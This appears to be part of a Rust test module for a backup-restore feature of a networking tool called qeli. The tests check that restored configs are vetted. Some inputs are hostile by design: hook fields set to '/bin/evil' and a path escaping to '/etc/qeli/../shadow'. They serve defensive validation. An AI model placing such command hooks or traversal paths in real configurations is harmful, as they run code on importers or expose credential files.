        let err = vet_config_file("server.conf", &staged, &srv("")).unwrap_err();
        assert!(
            err.contains("would not start"),
            "expected the validation gate to fire, got: {err}"
        );
    }

    #[test]
    fn restore_cannot_introduce_a_client_password_command() {
        // Executes on whoever imports the profile, so the same rule applies.
        let staged = "[qeli]\nserver = h:443\nuser = a\npassword_command = /bin/evil\n";
        let live = "[qeli]\nserver = h:443\nuser = a\n";
        assert!(vet_config_file("client-a.conf", staged, live).is_err());
    }

    #[test]
    fn restore_vets_the_active_server_config_without_a_conf_extension() {
        let dir = std::env::temp_dir().join(format!(
            "qeli-restore-vet-{}-{}",
            std::process::id(),
            RESTORE_SEQ.fetch_add(1, std::sync::atomic::Ordering::Relaxed)
        ));
        let root = dir.join("qeli");
        std::fs::create_dir_all(&root).unwrap();
        let active = root.join("server.ini");
        let users = root.join("users.conf");

        std::fs::write(&active, srv("")).unwrap();
        std::fs::write(&users, "").unwrap();
        std::fs::create_dir_all(root.join("identity")).unwrap();
        std::fs::write(root.join("identity/p.key"), [7u8; 32]).unwrap();
        assert!(vet_staged_tree(&root.to_string_lossy(), "/etc/qeli/server.ini").is_ok());

        std::fs::write(&active, srv("routing.post_up = /bin/evil\n")).unwrap();
        let hook_error = vet_staged_tree(&root.to_string_lossy(), "/etc/qeli/server.ini")
            .expect_err("a non-.conf main config must still be hook-vetted");
        assert!(hook_error.contains("post_up"), "{hook_error}");

        std::fs::write(&active, "this is not ini\n").unwrap();
        assert!(vet_staged_tree(&root.to_string_lossy(), "/etc/qeli/server.ini").is_err());

        let _ = std::fs::remove_dir_all(&dir);
    }

    #[test]
    fn restore_requires_and_validates_the_users_file_named_by_main_config() {
        let dir = std::env::temp_dir().join(format!(
            "qeli-restore-users-vet-{}-{}",
            std::process::id(),
            RESTORE_SEQ.fetch_add(1, std::sync::atomic::Ordering::Relaxed)
        ));
        let root = dir.join("qeli");
        std::fs::create_dir_all(&root).unwrap();
        std::fs::write(root.join("server.ini"), srv("")).unwrap();
        std::fs::create_dir_all(root.join("identity")).unwrap();
        std::fs::write(root.join("identity/p.key"), [7u8; 32]).unwrap();

        let missing = vet_staged_tree(&root.to_string_lossy(), "/etc/qeli/server.ini")
            .expect_err("a non-inline configuration cannot start without its users file");
        assert!(missing.contains("users.conf"), "{missing}");

        std::fs::write(
            root.join("users.conf"),
            "[user:alice]\npassword_hash = hash\nallowed_networks = definitely-not-a-cidr\n",
        )
        .unwrap();
        let malformed = vet_staged_tree(&root.to_string_lossy(), "/etc/qeli/server.ini")
            .expect_err("malformed access controls must not be restored");
        assert!(malformed.contains("allowed_networks"), "{malformed}");

        std::fs::write(
            root.join("users.conf"),
            "[user:alice]\npassword_hash = hash\nallowed_networks = 10.0.0.0/8\n",
        )
        .unwrap();
        assert!(vet_staged_tree(&root.to_string_lossy(), "/etc/qeli/server.ini").is_ok());

        let _ = std::fs::remove_dir_all(&dir);
    }

    #[test]
    fn restore_rejects_unrecognised_conf_content() {
        let err = vet_config_file("broken.conf", "this is not a qeli config", "")
            .expect_err("unrecognised .conf content must not be published");
        assert!(err.contains("not a valid qeli"), "{err}");
    }

    #[test]
    fn restore_relative_paths_cannot_escape_qeli() {
        assert_eq!(
            qeli_relative_path("/etc/qeli/nested/users.conf").as_deref(),
            Some(std::path::Path::new("nested/users.conf"))
        );
        assert!(qeli_relative_path("/etc/qeli/../shadow").is_none());
        assert!(qeli_relative_path("/etc/qeli").is_none());
        assert!(qeli_relative_path("/etc/qeli-other/server.conf").is_none());
    }

    #[test]
    fn publish_shape_checks_type_conflicts_before_publication() {
        let dir = std::env::temp_dir().join(format!(
            "qeli-restore-shape-{}-{}",
            std::process::id(),
            RESTORE_SEQ.fetch_add(1, std::sync::atomic::Ordering::Relaxed)
        ));
        let staged = dir.join("staged");
        let live = dir.join("live");
        std::fs::create_dir_all(staged.join("identity")).unwrap();
        std::fs::create_dir_all(live.join("identity")).unwrap();
        std::fs::write(staged.join("identity/current.key"), "new").unwrap();
        std::fs::write(live.join("identity/current.key"), "old").unwrap();
        std::fs::write(live.join("identity/stale.key"), "stale").unwrap();

        assert!(vet_publish_shape(&staged, &live).is_ok());

        std::fs::remove_dir_all(live.join("identity")).unwrap();
        std::fs::write(live.join("identity"), "not a directory").unwrap();
        let mismatch = vet_publish_shape(&staged, &live)
            .expect_err("a file/directory mismatch must fail before publication");
        assert!(mismatch.contains("type mismatch"), "{mismatch}");

        let _ = std::fs::remove_dir_all(&dir);
    }
}

#[cfg(test)]
#[path = "backup_io_tests.rs"]
mod io_tests;
